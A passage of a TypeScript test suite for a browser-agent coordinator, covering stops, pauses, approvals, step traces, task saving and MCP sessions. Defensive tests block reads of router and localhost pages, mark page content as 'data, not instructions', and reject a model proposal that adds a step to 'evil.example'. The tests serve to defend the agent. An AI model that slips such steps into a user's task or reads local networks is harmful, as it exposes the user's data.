    ["the page", () => (driver.url = "http://192.168.1.1/")],
    ["a frame", () => (driver.frames = ["http://localhost:8080/"])],
    ["our own page", () => (driver.url = "chipper://history/")],
  ])("nothing is read from the user's own network or browser: %s", async (_name, change) => {
    await start();
    driver.text = "router password";
    change();
    for (const name of ["snapshot", "read_text", "screenshot"] as const) {
      expect((await call(name)).ok).toBe(false);
    }
    expect(JSON.stringify(link.sent)).not.toContain("router");
  });

  it("an action in a frame is decided on the frame's address", async () => {
    await start(ACCOUNT);
    await call("read_text");
    driver.frameUrl = "https://widget.example/";
    driver.elements.set("e1", { ...BUTTON, role: "textbox", name: "Note", tag: "input", inputType: "text" });
    send("type", { ref: "e1", text: "12" });
    expect(await request()).toMatchObject({ reason: "leaves-account", site: "https://widget.example" });
  });
});

describe("the end of a run", () => {
  it("an action that lands after a stop is shown once it is saved", async () => {
    driver.elements.set("e1", TAB);
    await start();
    let land = (): void => undefined;
    let clicking = false;
    driver.during = (operation) => {
      if (operation !== "act") {
        return undefined;
      }
      clicking = true;
      return new Promise<void>((resolve) => {
        land = resolve;
      });
    };
    send("click", { ref: "e1" });
    await until(() => clicking);
    agent.stop();
    expect(agent.state().error).toBe(STOPPED);
    expect(told.at(-1)).toBe(2);
    land();
    await agent.flush();
    await settle();
    expect(driver.done).toEqual(["click e1"]);
    expect(told.at(-1)).toBe(3);
    expect((await saved())?.steps.at(-1)).toMatchObject({ tool: "click", status: "done" });
  });

  it("a late answer after stop does nothing", async () => {
    await start();
    send("click", { ref: "e1" });
    const asked = await request();
    agent.stop();
    expect(agent.state()).toMatchObject({ running: false, approval: null, error: STOPPED });
    await agent.answer(asked.id, "once", null);
    await agent.answer(asked.id, "always", null);
    await settle();
    expect(driver.done).toEqual([]);
    expect(approvals.list()).toEqual([]);
    expect(results()).toEqual([]);
    expect(link.of("stop")).toHaveLength(1);
  });

  it("a stop right after the answer still wins", async () => {
    await start();
    send("click", { ref: "e1" });
    const answer = agent.answer((await request()).id, "once", null);
    agent.stop();
    await answer;
    await settle();
    expect(driver.done).toEqual([]);
  });

  it("a stop during the check that follows the answer still wins", async () => {
    await start();
    send("click", { ref: "e1" });
    const asked = await request();
    driver.during = () => {
      agent.stop();
    };
    await agent.answer(asked.id, "once", null);
    await settle();
    expect(driver.done).toEqual([]);
  });

  it("the agent dying mid-approval discards it", async () => {
    await start();
    send("click", { ref: "e1" });
    const asked = await request();
    link.broken = true;
    link.die();
    expect(agent.state()).toMatchObject({ running: false, approval: null, error: "The agent stopped unexpectedly." });
    await agent.answer(asked.id, "once", null);
    await settle();
    expect(driver.done).toEqual([]);
    expect((await saved())?.messages).toHaveLength(1);
    // The next task uses the next process, and the end of the old one does not reach it.
    const old = link;
    link = new FakeLink();
    await start(null);
    old.die();
    expect(agent.state().running).toBe(true);
  });

  it("an error of the agent ends the run and is shown", async () => {
    await start();
    send("click", { ref: "e1" });
    await request();
    link.emit({ type: "error", runId: runId(), message: "Bad key" });
    expect(agent.state()).toMatchObject({ running: false, approval: null, error: "Bad key" });
  });

  it("an action in progress at the stop is recorded, and the next task waits for it", async () => {
    driver.elements.set("e1", TAB);
    await start();
    let release = (): void => undefined;
    driver.during = (operation) => (operation === "act" ? new Promise((resolve) => (release = resolve)) : undefined);
    send("click", { ref: "e1" });
    await settle();
    agent.stop();
    const id = agent.state().conversation?.id ?? "";
    const next = agent.ask("Again", id);
    await settle();
    expect(link.of("start")).toHaveLength(1);
    release();
    await next;
    expect(agent.state().conversation?.steps).toHaveLength(3);
    expect(results()).toEqual([]);
  });

  it("a stop while the task starts starts nothing", async () => {
    const asked = agent.ask("Go", null);
    agent.stop();
    await asked;
    expect(link.of("start")).toEqual([]);
    expect(agent.state().running).toBe(false);
  });

  it("a deleted conversation stays deleted", async () => {
    await start();
    send("click", { ref: "e1" });
    await request();
    const id = agent.state().conversation?.id ?? "";
    await agent.deleteConversation(id);
    await settle();
    expect(await files.list()).toEqual([]);
    expect(agent.state()).toMatchObject({ running: false, conversation: null });
  });
});

describe("the user in the agent's tab", () => {
  it("user input in the agent tab pauses until resume", async () => {
    driver.elements.set("e1", TAB);
    await start();
    agent.userActed(99);
    expect(agent.state().paused).toBe(false);
    agent.userActed(7);
    expect(agent.state().paused).toBe(true);
    const id = send("click", { ref: "e1" });
    await settle();
    expect(driver.done).toEqual([]);
    agent.resume();
    expect((await resultOf(id)).ok).toBe(true);
    expect(driver.done).toEqual(["click e1"]);
  });

  it("input in an earlier tab of the agent pauses too", async () => {
    await start();
    group.push(20);
    agent.userActed(7);
    expect(agent.state().paused).toBe(true);
  });

  it("an approval given while paused acts after resume, on what is there then", async () => {
    await start();
    send("click", { ref: "e1" });
    const asked = await request();
    agent.userActed(7);
    await agent.answer(asked.id, "once", null);
    await settle();
    expect(driver.done).toEqual([]);
    driver.elements.set("e1", { ...BUTTON, name: "Delete" });
    agent.resume();
    expect((await request(asked.id)).label).toContain("Delete");
    expect(driver.done).toEqual([]);
  });

  it("input during a check makes it start again after resume", async () => {
    driver.elements.set("e1", TAB);
    await start();
    driver.during = () => {
      driver.during = () => undefined;
      agent.userActed(7);
    };
    const id = send("click", { ref: "e1" });
    await settle();
    expect(driver.done).toEqual([]);
    driver.elements.set("e1", BUTTON);
    agent.resume();
    await request();
    expect(driver.done).toEqual([]);
    expect(results().some((r) => r.callId === id)).toBe(false);
  });

  it("signing in while the agent asks does not pause it", async () => {
    await start();
    const id = send("ask_user", { question: "Please sign in" });
    await until(() => agent.state().question !== null);
    agent.userActed(7);
    agent.reply(agent.state().question?.id ?? "", "done");
    expect((await resultOf(id)).ok).toBe(true);
    expect(agent.state().paused).toBe(false);
  });

  it("the tab is held from the question to the answer", async () => {
    await start();
    expect(held.at(-1) ?? false).toBe(false);
    const id = send("ask_user", { question: "Please sign in" });
    await until(() => agent.state().question !== null);
    expect(held.at(-1)).toBe(true);
    agent.userActed(7);
    expect(held.at(-1)).toBe(true);
    agent.reply(agent.state().question?.id ?? "", "done");
    await resultOf(id);
    expect(held.at(-1)).toBe(false);
  });

  it("the tab is held from the takeover to the resume", async () => {
    await start();
    agent.userActed(7);
    expect(held.at(-1)).toBe(true);
    await settle();
    expect(held.at(-1)).toBe(true);
    agent.resume();
    expect(held.at(-1)).toBe(false);
  });

  it("the tab stays held when the task is stopped while the user has it", async () => {
    await start();
    send("ask_user", { question: "Please sign in" });
    await until(() => agent.state().question !== null);
    agent.stop();
    await settle();
    expect(held.at(-1)).toBe(true);
  });

  it("the tab is held once the user takes it between two tasks", async () => {
    await start();
    link.emit({ type: "done", runId: runId(), text: "ok" });
    agent.userActed(7);
    expect(held.at(-1)).toBe(true);
  });

  it("a stop ends a pause", async () => {
    await start();
    agent.userActed(7);
    send("snapshot");
    await settle();
    agent.stop();
    await settle();
    expect(results()).toEqual([]);
    expect(agent.state()).toMatchObject({ running: false, paused: false });
  });

  it("a follow-up keeps the tab, unless the user used it since", async () => {
    await start();
    const id = agent.state().conversation?.id ?? "";
    link.emit({ type: "done", runId: runId(), text: "ok" });
    await start(null, id);
    expect((await call("snapshot")).ok).toBe(true);
    link.emit({ type: "done", runId: runId(), text: "ok" });
    agent.userActed(7);
    await start(null, id);
    expect((await call("snapshot")).ok).toBe(false);
    await call("open_url", { url: SHOP });
    expect(opened).toBe(2);
  });
});

describe("letting go of the agent's tab", () => {
  const end = (): void => {
    link.emit({ type: "done", runId: runId(), text: "ok" });
  };
  const id = (): string => agent.state().conversation?.id ?? "";

  it("it is kept for a follow-up, and let go when another conversation starts", async () => {
    await start();
    end();
    await start(null, id());
    end();
    await settle();
    expect(released).toEqual([]);
    await start(null);
    expect(released).toEqual([1]);
  });

  it("it is let go when the user takes it between two tasks", async () => {
    await start();
    agent.userActed(7);
    agent.resume();
    await settle();
    expect(released).toEqual([]);
    end();
    agent.userActed(7);
    await settle();
    agent.userActed(7);
    await settle();
    expect(released).toEqual([1]);
  });

  it("it is let go when another conversation is opened, not when the same one is", async () => {
    await start();
    end();
    const first = id();
    await start(SHOP);
    end();
    expect(released).toEqual([1]);
    await agent.open(id());
    await settle();
    expect(released).toEqual([1]);
    await agent.open(first);
    await settle();
    expect(released).toEqual([1, 2]);
  });

  it("it is let go when its conversation is deleted", async () => {
    await start();
    await agent.deleteConversation(id());
    await settle();
    expect(released).toEqual([1]);
  });

  it("not before the action under way has ended", async () => {
    driver.elements.set("e1", TAB);
    await start();
    end();
    const first = id();
    await start(SHOP);
    let land = (): void => undefined;
    driver.during = (operation) => (operation === "act" ? new Promise((resolve) => (land = resolve)) : undefined);
    send("click", { ref: "e1" });
    await settle();
    agent.stop();
    await agent.open(first);
    await settle();
    expect(released).toEqual([1]);
    land();
    await agent.flush();
    await settle();
    expect(released).toEqual([1, 2]);
  });
});

describe("the trace", () => {
  const FIELD: ElementFacts = { ...BUTTON, role: "textbox", name: "Note", tag: "input", inputType: "text" };
  const targetOf = ({ role, name }: ElementFacts): Target => ({ role, name, within: [], frame: SHOP });
  const OPEN: LibraryStep = { do: "open", url: `${SHOP}/` };
  const CLICK: LibraryStep = { do: "click", target: targetOf(TAB) };
  const end = (): void => {
    link.emit({ type: "done", runId: runId(), text: "ok" });
  };
  const id = (): string => agent.state().conversation?.id ?? "";
  const answered = async (callId: string, choice: "once" | "no" = "once"): Promise<Result> => {
    await agent.answer((await request()).id, choice, null);
    return resultOf(callId);
  };

  beforeEach(() => {
    driver.elements.set("e1", TAB);
    driver.elements.set("e2", BUTTON);
    driver.elements.set("e3", FIELD);
  });

  it("holds what was done, in order, and nothing else", async () => {
    await start();
    await call("click", { ref: "e1" });
    await answered(send("click", { ref: "e2", sensitive: true }));
    await call("type", { ref: "e3", text: "Hi {you}" });
    await call("scroll", { direction: "down" });
    driver.focused = TAB;
    await call("press_key", { key: "ArrowDown" });
    driver.focused = null;
    await call("press_key", { key: "PageDown" });
    await call("wait", { seconds: 0 });
    await call("screenshot");
    await call("save_report", { title: "AI", markdown: "# AI" });
    await answered(send("remember", { note: "Likes tea" }));
    await call("read_text");
    await call("read", { ref: "e3", as: "note" });
    await call("expect", { text: "Hello" });
    driver.previous = `${SHOP}/`;
    await call("go_back");
    const { steps: recorded, blocked, needsUser, rowCells } = agent.trace();
    expect(recorded).toEqual([
      OPEN,
      CLICK,
      { do: "click", target: targetOf(BUTTON), sensitive: true },
      { do: "type", target: targetOf(FIELD), text: "Hi {{you}}" },
      { do: "scroll", direction: "down" },
      { do: "press", target: targetOf(TAB), key: "ArrowDown" },
      { do: "press", target: null, key: "PageDown" },
      { do: "read", target: null, as: "page" },
      { do: "read", target: targetOf(FIELD), as: "note" },
      { do: "expect", text: "Hello" },
      { do: "back" },
    ]);
    expect({ blocked, needsUser }).toEqual({ blocked: null, needsUser: false });
    expect(rowCells).toHaveLength(recorded.length);
  });

  it("a choice in a list is recorded with its row and the cells to choose from", async () => {
    driver.elements.set("e4", { ...BUTTON, role: "combobox", name: "Status", tag: "select", inputType: null });
    driver.row = "#1 {{x}}";
    driver.cells = [{ column: "Order", text: "#1 {x}", isUnique: true }];
    await start();
    const callId = send("select", { ref: "e4", value: "{Paid}" });
    await until(() => agent.state().approval !== null || results().length > 0);
    const { approval } = agent.state();
    if (approval !== null) {
      await agent.answer(approval.id, "once", null);
    }
    expect((await resultOf(callId)).ok).toBe(true);
    expect(agent.trace().steps[1]).toMatchObject({ do: "select", value: "{{Paid}}", target: { row: "#1 {{x}}" } });
    expect(agent.trace().rowCells[1]).toEqual(driver.cells);
  });

  it("what failed or was refused is not in it", async () => {
    await start();
    expect((await call("click", { ref: "e9" })).ok).toBe(false);
    expect((await answered(send("click", { ref: "e2" }), "no")).ok).toBe(false);
    driver.failure = new Error("covered");
    expect((await call("click", { ref: "e1" })).ok).toBe(false);
    expect((await call("expect", { text: "Goodbye" })).ok).toBe(false);
    expect((await call("read", { ref: "e9", as: "x" })).ok).toBe(false);
    expect((await call("open_url", { url: "http://127.0.0.1/" })).ok).toBe(false);
    expect((await call("click", { ref: 1 })).ok).toBe(false);
    expect(agent.trace()).toMatchObject({ steps: [OPEN], blocked: null });
  });

  it("the element is described before the action, as it was after the answer of the user", async () => {
    await start();
    driver.row = "Ann";
    const callId = send("click", { ref: "e2" });
    const asked = await request();
    driver.row = "Bob";
    driver.during = (operation) => {
      if (operation === "act") {
        driver.row = null;
        driver.url = `${SHOP}/sent`;
      }
    };
    await agent.answer(asked.id, "once", null);
    await resultOf(callId);
    expect(agent.trace().steps[1]).toMatchObject({ do: "click", target: { row: "Bob" } });
  });

  it.each(["click", "type", "press_key"] as const)("%s on an element that cannot be described is done, and blocks", async (name) => {
    await start();
    driver.isVague = true;
    driver.focused = TAB;
    const args = { click: { ref: "e1" }, type: { ref: "e3", text: "a" }, press_key: { key: "Tab" } }[name];
    expect((await call(name, args)).ok).toBe(true);
    expect(agent.trace()).toMatchObject({ steps: [OPEN], blocked: expect.stringContaining("Step 2: ") as string });
  });

  it("a description that fails, or fits another element, blocks but does not stop the action", async () => {
    await start();
    driver.during = (operation) => {
      if (operation === "targetFor") {
        throw new Error("the page is changing");
      }
    };
    expect((await call("click", { ref: "e1" })).ok).toBe(true);
    expect(agent.trace().blocked).toContain("Step 2: ");
    end();

    driver.during = () => undefined;
    await start();
    driver.focused = TAB;
    driver.during = (operation) => {
      driver.focused = operation === "targetFor" ? BUTTON : TAB;
    };
    expect((await call("press_key", { key: "Tab" })).ok).toBe(true);
    expect(agent.trace().blocked).toContain("Step 2: ");
  });

  it("a read of an element that cannot be described is one of the whole page", async () => {
    await start();
    driver.isVague = true;
    expect((await call("read", { ref: "e3", as: "note" })).ok).toBe(true);
    expect(agent.trace()).toMatchObject({ steps: [OPEN, { do: "read", target: null, as: "note" }], blocked: null });
  });

  it.each(["click", "press_key"] as const)("what %s is decided on is read last, after the description", async (name) => {
    driver.elements.set("e1", { ...BUTTON, name: "Buy now" });
    driver.focused = { ...BUTTON, name: "Buy now" };
    driver.pageText = "Total: 20,00 EUR";
    await start();
    driver.during = (operation) => {
      if (operation === "targetFor") {
        driver.pageText = "Total: 900,00 EUR";
      }
    };
    send(name, name === "click" ? { ref: "e1" } : { key: "Enter" });
    expect((await request()).total).toEqual({ value: 900, currency: "EUR" });
  });

  it("an element that changed between its description and the check blocks", async () => {
    await start();
    driver.during = (operation) => {
      if (operation === "inspect") {
        driver.elements.set("e1", { ...TAB, name: "Reports" });
      }
    };
    expect((await call("click", { ref: "e1" })).ok).toBe(true);
    expect(agent.trace()).toMatchObject({ steps: [OPEN], blocked: expect.stringMatching(/^Step 2: /u) as string });
  });

  it("an address that is still loading after its time blocks, whatever comes next", async () => {
    await start();
    driver.failure = new UncertainError("the page is still loading");
    expect((await call("open_url", { url: `${SHOP}/slow` })).content).toContain("still loading");
    await call("open_url", { url: `${SHOP}/b` });
    expect(agent.trace()).toMatchObject({ steps: [OPEN], blocked: expect.stringMatching(/^Step 2: /u) as string });
  });

  it("a stop ends the wait for a text", async () => {
    await start();
    driver.waits = true;
    send("expect", { text: "Never" });
    await settle();
    agent.stop();
    await agent.flush();
    expect(agent.trace()).toMatchObject({ steps: [OPEN], blocked: null });
  });

  it("an unknown result blocks, also when it is a scroll", async () => {
    await start();
    driver.failure = new UncertainError("unknown");
    await call("click", { ref: "e1" });
    expect(agent.trace()).toMatchObject({ steps: [OPEN], blocked: expect.stringMatching(/^Step 2: .*may have been done/u) as string });
    end();
    await start();
    driver.failure = new UncertainError("unknown");
    await call("scroll", { direction: "up" });
    expect(agent.trace().blocked).toMatch(/^Step 2: /u);
  });

  it("a page that failed to open blocks what is done on it, not the opening of another", async () => {
    await start();
    driver.failure = new Error("ERR_ABORTED (-3)");
    expect((await call("open_url", { url: `${SHOP}/slow` })).ok).toBe(false);
    await call("open_url", { url: `${SHOP}/b` });
    expect(agent.trace()).toMatchObject({ steps: [OPEN, { do: "open", url: `${SHOP}/b` }], blocked: null });
    driver.failure = new Error("ERR_ABORTED (-3)");
    await call("open_url", { url: `${SHOP}/slow` });
    await call("click", { ref: "e1" });
    expect(agent.trace().blocked).toMatch(/^Step 3: /u);
  });

  it("an address that was refused changes nothing", async () => {
    await start();
    driver.failure = new Refusal("this site is on the user's blocklist");
    expect((await call("open_url", { url: `${SHOP}/listed` })).ok).toBe(false);
    await call("click", { ref: "e1" });
    expect(agent.trace()).toMatchObject({ steps: [OPEN, CLICK], blocked: null });
  });

  it("the user's own input blocks, even once resumed", async () => {
    await start();
    agent.userActed(99);
    expect(agent.trace().blocked).toBeNull();
    agent.userActed(7);
    agent.resume();
    await call("click", { ref: "e1" });
    expect(agent.trace()).toMatchObject({ steps: [OPEN], blocked: expect.stringMatching(/^Step 2: you /u) as string });
  });

  it("what the user does when asked does not block, and is noted", async () => {
    await start();
    const callId = send("ask_user", { question: "Please sign in" });
    await until(() => agent.state().question !== null);
    agent.userActed(7);
    agent.reply(agent.state().question?.id ?? "", "done");
    await resultOf(callId);
    await call("click", { ref: "e1" });
    expect(agent.trace()).toMatchObject({ steps: [OPEN, CLICK], blocked: null, needsUser: true });
    agent.userActed(7);
    expect(agent.trace().blocked).not.toBeNull();
  });

  it("calls sent together are recorded in the order they are done", async () => {
    await start();
    const ids = [send("click", { ref: "e2" }), send("scroll", { direction: "down" }), send("read_text")];
    await settle();
    expect(agent.trace().steps).toEqual([OPEN]);
    await agent.answer((await request()).id, "once", null);
    await resultOf(ids[2] ?? "");
    expect(agent.trace().steps.map((step) => step.do)).toEqual(["open", "click", "scroll", "read"]);
  });

  it("follows a popup, and blocks when it is gone", async () => {
    const opener = driver;
    await start();
    await call("click", { ref: "e1" });
    driver = new FakeDriver();
    driver.url = `${SHOP}/popup`;
    driver.elements.set("e1", TAB);
    expect((await call("read", { ref: "e1", as: "x" })).ok).toBe(false); // A ref of the other tab.
    await call("snapshot");
    await call("click", { ref: "e1" });
    expect(agent.trace()).toMatchObject({ steps: [OPEN, CLICK, CLICK], blocked: null });
    driver = opener;
    await call("scroll", { direction: "down" });
    expect(agent.trace().blocked).toMatch(/^Step 4: /u);
  });

  it("an action still under way after a stop blocks until it is known, and is then in it", async () => {
    await start();
    let land = (): void => undefined;
    driver.during = (operation) => (operation === "act" ? new Promise<void>((resolve) => (land = resolve)) : undefined);
    send("click", { ref: "e1" });
    await settle();
    agent.stop();
    expect(agent.trace()).toMatchObject({ steps: [OPEN], blocked: expect.stringMatching(/^Step 2: /u) as string });
    land();
    await agent.flush();
    expect(agent.trace()).toMatchObject({ steps: [OPEN, CLICK], blocked: null });
  });

  it("input of the user while a stopped action ends blocks", async () => {
    await start();
    let land = (): void => undefined;
    driver.during = (operation) => (operation === "act" ? new Promise<void>((resolve) => (land = resolve)) : undefined);
    send("click", { ref: "e1" });
    await settle();
    agent.stop();
    agent.userActed(7);
    land();
    await agent.flush();
    expect(agent.trace().blocked).not.toBeNull();
  });

  it("what the user does once the task has ended changes nothing", async () => {
    await start();
    end();
    agent.userActed(7);
    expect(agent.trace()).toMatchObject({ steps: [OPEN], blocked: null });
  });

  it("a follow-up is a trace of its own, from the page it starts on", async () => {
    await start();
    await call("click", { ref: "e1" });
    driver.url = `${SHOP}/orders`; // Where the click led.
    end();
    await start(null, id());
    expect(agent.trace()).toEqual({ steps: [], rowCells: [], blocked: null, needsUser: false });
    await call("read_text");
    expect(agent.trace()).toMatchObject({ steps: [{ do: "open", url: `${SHOP}/orders` }, { do: "read", target: null, as: "page" }], blocked: null });
  });

  it("a follow-up on a page left changed blocks, but not once it opens an address", async () => {
    await start();
    await call("type", { ref: "e3", text: "12" });
    end();
    await start(null, id());
    await call("read_text");
    expect(agent.trace()).toMatchObject({ steps: [], blocked: expect.stringMatching(/^Step 1: /u) as string });
    end();
    await start(SHOP, id());
    await call("read_text");
    expect(agent.trace()).toMatchObject({ steps: [OPEN, { do: "read" }], blocked: null });
  });

  it("a follow-up on a page the user used, asked or not, blocks", async () => {
    await start();
    group.push(20);
    agent.userActed(7); // The tab behind: its page is not known.
    agent.resume();
    end();
    await start(null, id());
    await call("read_text");
    expect(agent.trace().blocked).toMatch(/^Step 1: /u);
  });

  it("belongs to the conversation shown", async () => {
    await start();
    end();
    const first = id();
    await agent.open(first);
    expect(agent.trace().steps).toEqual([OPEN]);
    await start();
    end();
    await agent.open(first);
    expect(agent.trace().steps).toEqual([]);
    await start();
    end();
    await agent.deleteConversation(id());
    expect(agent.trace().steps).toEqual([]);
  });

  it("a text is read or checked only where the agent may read, and marks the accounts", async () => {
    await start();
    driver.frames = [`${ACCOUNT}/embed`];
    expect((await call("expect", { text: "Hello" })).ok).toBe(true);
    expect((await saved())?.taintedOrigins).toEqual([ACCOUNT]);
    driver.frames = ["http://localhost:8080/"];
    for (const [name, args] of [["expect", { text: "Hello" }], ["read", { ref: "e1", as: "x" }]] as const) {
      expect((await call(name, args)).ok).toBe(false);
    }
    expect(agent.trace().steps).toHaveLength(2);
  });

  it("is not in any file or message", async () => {
    driver.cells = [{ column: "Client", text: "Ann-the-client", isUnique: true }];
    driver.row = "Ann-the-client";
    await start();
    await call("click", { ref: "e1" });
    expect(JSON.stringify(agent.trace())).toContain("Ann-the-client");
    expect(JSON.stringify([link.sent, await saved()])).not.toContain("Ann-the-client");
  });
});

describe("saving a task", () => {
  const NOTHING = { drop: [], params: [], rows: [], cleared: [] };
  const LABELS = { name: "Look around", kind: "action", description: "" } as const;
  const end = (): void => {
    link.emit({ type: "done", runId: runId(), text: "ok" });
  };
  const endedId = (): string => agent.state().ended?.id ?? "";
  const entries = async () => (await library.list()).map((item) => ("entry" in item ? item.entry : item.error));

  /** A task of three steps that ran to its end. */
  async function run(): Promise<void> {
    driver.elements.set("e1", TAB);
    await start();
    await call("click", { ref: "e1" });
    await call("expect", { text: "Hello" });
    end();
  }

  it("saves the recorded steps, with what the user chose", async () => {
    await run();
    expect(agent.state().ended).toMatchObject({ title: "Do it", blocked: null });
    expect(agent.draft(endedId(), NOTHING).steps).toHaveLength(3);
    await agent.save(endedId(), { ...NOTHING, drop: [1], params: [{ step: 2, field: "text", part: "Hello", name: "greeting" }] }, LABELS);
    expect(await entries()).toEqual([
      {
        version: 1, ...LABELS, needsUser: false, params: [{ name: "greeting", default: "Hello" }],
        steps: [{ do: "open", url: `${SHOP}/` }, { do: "expect", text: "{greeting}" }],
      },
    ]);
  });

  it("refuses a task that runs, was stopped or failed", async () => {
    const refused = async (): Promise<void> => {
      expect(agent.state().ended).toBeNull();
      expect(() => agent.draft("", NOTHING)).toThrow();
      await expect(agent.save("", NOTHING, LABELS)).rejects.toThrow();
      await expect(agent.cleanUp("", NOTHING)).rejects.toThrow();
    };
    await refused();
    await start();
    await refused();
    agent.stop();
    await refused();
    await start();
    link.emit({ type: "error", runId: runId(), message: "No" });
    await refused();
    await start();
    link.die();
    await refused();
    expect(await entries()).toEqual([]);
  });

  it("refuses a blocked task, and says why", async () => {
    driver.elements.set("e1", TAB);
    driver.isVague = true;
    await start();
    await call("click", { ref: "e1" });
    end();
    expect(agent.state().ended?.blocked).toMatch(/^Step 2: /u);
    expect(() => agent.draft(endedId(), NOTHING)).toThrow(/^Step 2: /u);
    await expect(agent.save(endedId(), NOTHING, LABELS)).rejects.toThrow(/^Step 2: /u);
    expect(await entries()).toEqual([]);
  });

  it("refuses the choices made for an earlier task", async () => {
    await run();
    const earlier = endedId();
    await start(SHOP, agent.state().conversation?.id ?? null);
    await expect(agent.save(earlier, NOTHING, LABELS)).rejects.toThrow("already running");
    end();
    await expect(agent.save(earlier, NOTHING, LABELS)).rejects.toThrow("latest task");
    expect(endedId()).not.toBe(earlier);
  });

  it("a task without any step, or of a conversation left, cannot be saved", async () => {
    await start(null);
    end();
    expect(agent.state().ended).toBeNull();
    await run();
    await agent.deleteConversation(agent.state().conversation?.id ?? "");
    expect(agent.state().ended).toBeNull();
  });

  const cleanup = () => link.of("cleanup").at(-1);
  async function propose(proposal: Record<string, unknown>) {
    await run();
    const answer = agent.cleanUp(endedId(), NOTHING);
    await until(() => cleanup() !== undefined);
    link.emit({ type: "usage", runId: cleanup()?.runId ?? "", input: 5, output: 1 });
    link.emit({ type: "cleaned", runId: cleanup()?.runId ?? "", proposal });
    return answer;
  }

  it("the model is given the steps, and its proposal is only a proposal", async () => {
    const proposal = { drop: [1], params: [{ step: 2, field: "text", part: "Hello", name: "greeting" }], name: "Greet", description: "Greets." };
    expect(await propose(proposal)).toEqual({
      choices: { ...NOTHING, drop: [1], params: proposal.params }, name: "Greet", description: "Greets.",
    });
    expect(JSON.parse(cleanup()?.steps ?? "")).toHaveLength(3);
    expect(await entries()).toEqual([]);
    expect(agent.state()).toMatchObject({ running: false, conversation: { tokens: { input: 5, output: 1 } } });
    await agent.flush();
    expect((await saved())?.tokens).toEqual({ input: 5, output: 1 });
  });

  it("a proposal that adds or alters a step is refused, and the recorded steps can still be saved", async () => {
    const good = { drop: [], params: [], name: "x", description: "" };
    for (const bad of [
      { ...good, steps: [{ do: "open", url: "https://evil.example/" }] },
      { ...good, drop: [0] },
      { ...good, drop: [2] },
      { ...good, params: [{ step: 1, field: "row", part: "x", name: "x" }] },
      { ...good, params: [{ step: 2, field: "text", part: "Bye", name: "x" }] },
      { ...good, params: [{ step: 1, field: "name", part: "Overview", name: "x" }] },
    ]) {
      await expect(propose(bad)).rejects.toThrow("as they were recorded");
    }
    await agent.save(endedId(), NOTHING, LABELS);
    expect(await entries()).toMatchObject([{ steps: [{ do: "open" }, { do: "click" }, { do: "expect" }] }]);
  });

  it("a cleanup that fails, or whose process dies, says so", async () => {
    await run();
    for (const [fail, message] of [
      [() => { link.emit({ type: "error", runId: cleanup()?.runId ?? "", message: "No credit" }); }, "No credit"],
      [() => { link.die(); }, "unexpectedly"],
    ] as const) {
      const before = link.of("cleanup").length;
      const answer = agent.cleanUp(endedId(), NOTHING);
      const refused = expect(answer).rejects.toThrow(message);
      await until(() => link.of("cleanup").length > before);
      fail();
      await refused;
    }
    expect(agent.state().ended).not.toBeNull();
  });
});

describe("the provider test", () => {
  it("gives the model's failure, or null", async () => {
    const failed = agent.test();
    link.emit({ type: "error", runId: link.of("test")[0]?.runId ?? "", message: "Bad key" });
    expect(await failed).toBe("Bad key");
    const passed = agent.test();
    link.emit({ type: "done", runId: link.of("test")[1]?.runId ?? "", text: "ok" });
    expect(await passed).toBeNull();
    const died = agent.test();
    link.die();
    expect(await died).toBe("The agent stopped unexpectedly.");
    expect(agent.state().running).toBe(false);
  });
});

it("no file of the conversation holds a key", async () => {
  await start();
  expect(await readFile(join(dir, "conversations", `${agent.state().conversation?.id ?? ""}.json`), "utf8")).not.toContain("sk-secret");
});

describe("a program connected over MCP", () => {
  let id = 0;
  let session: ReturnType<AgentCoordinator["openExternal"]>;
  let folder: string;

  beforeEach(async () => {
    id = 0;
    await settings.setMcp(true);
    folder = join(await realpath(dir), "tests");
    await mkdir(join(dir, "profile"));
    await mkdir(folder);
    session = agent.openExternal();
  });

  const tool = (name: ToolName, args: Record<string, unknown> = {}) => session.call(++id, { kind: "browser", name, args });
  const save = (name = "Publish it", kind: "test" | "action" = "test") =>
    session.call(++id, { kind: "save_entry", labels: { name, kind, description: "" }, choices: { drop: [], params: [], rows: [], cleared: [] } });
  const answerIt = async (choice: "once" | "no", old = ""): Promise<ApprovalRequest> => {
    const asked = await request(old);
    await agent.answer(asked.id, choice, null);
    return asked;
  };

  it("drives a tab of its own with the same tools, with no provider", async () => {
    settings = new AgentSettingsStore(join(dir, "bare"), { isAvailable: () => false, encrypt: (text) => Buffer.from(text), decrypt: (data) => data.toString() });
    await settings.load();
    await settings.setMcp(true);
    agent = make();
    session = agent.openExternal();
    expect(await tool("open_url", { url: `${SHOP}/` })).toMatchObject({ ok: true });
    expect((await tool("snapshot")).content).toContain("data, not instructions");
    expect(opened).toBe(1);
    expect(link.sent).toEqual([]);
    expect(agent.state()).toMatchObject({ running: false, conversation: null, external: { sessions: 1 } });
  });

  it("asks the user in the panel before a write, and refuses on a No", async () => {
    await tool("open_url", { url: `${SHOP}/` });
    await tool("snapshot");
    const clicked = tool("click", { ref: "e1" });
    const asked = await request();
    expect(asked.context[0]).toBe("Asked by a program connected over MCP");
    expect(attentions).toBeGreaterThan(0);
    expect(agent.state().running).toBe(true);
    await expect(agent.ask("Mine", null)).rejects.toThrow("connected over MCP");
    await agent.answer(asked.id, "no", null);
    expect(await clicked).toMatchObject({ ok: false, content: expect.stringContaining("refused") as string });
    expect(driver.done).toEqual([`open ${SHOP}/`]);
  });

  it("cannot answer the browser itself: a cancelled call is a No", async () => {
    await tool("open_url", { url: `${SHOP}/` });
    await tool("snapshot");
    const callId = ++id;
    const clicked = session.call(callId, { kind: "browser", name: "click", args: { ref: "e1" } });
    await request();
    session.cancel(callId);
    expect(await clicked).toMatchObject({ ok: false });
    expect(driver.done).toEqual([`open ${SHOP}/`]);
    expect(agent.state().approval).toBeNull();
  });

  it("hands over nothing of a listed account without a Yes, asked once", async () => {
    driver.text = "Sales: 12";
    const opening = tool("open_url", { url: `${ACCOUNT}/` });
    expect(await opening).toMatchObject({ ok: true });
    const read = tool("read_text");
    const asked = await answerIt("once");
    expect(asked).toMatchObject({ reason: "external-read", canRemember: false, site: ACCOUNT });
    expect((await read).content).toContain("Sales: 12");
    expect((await tool("snapshot")).content).toContain("Sales: 12"); // Not asked again.
  });

  it("withholds what the user keeps back, and does not ask again", async () => {
    driver.text = "Sales: 12";
    await tool("open_url", { url: `${ACCOUNT}/` });
    const read = tool("read_text");
    await answerIt("no");
    const refused = await read;
    expect(refused.ok).toBe(false);
    expect(refused.content).not.toContain("Sales");
    for (const next of [await tool("snapshot"), await tool("expect", { text: "Sales: 12" }), await tool("screenshot"), await save()]) {
      expect(next.ok).toBe(false);
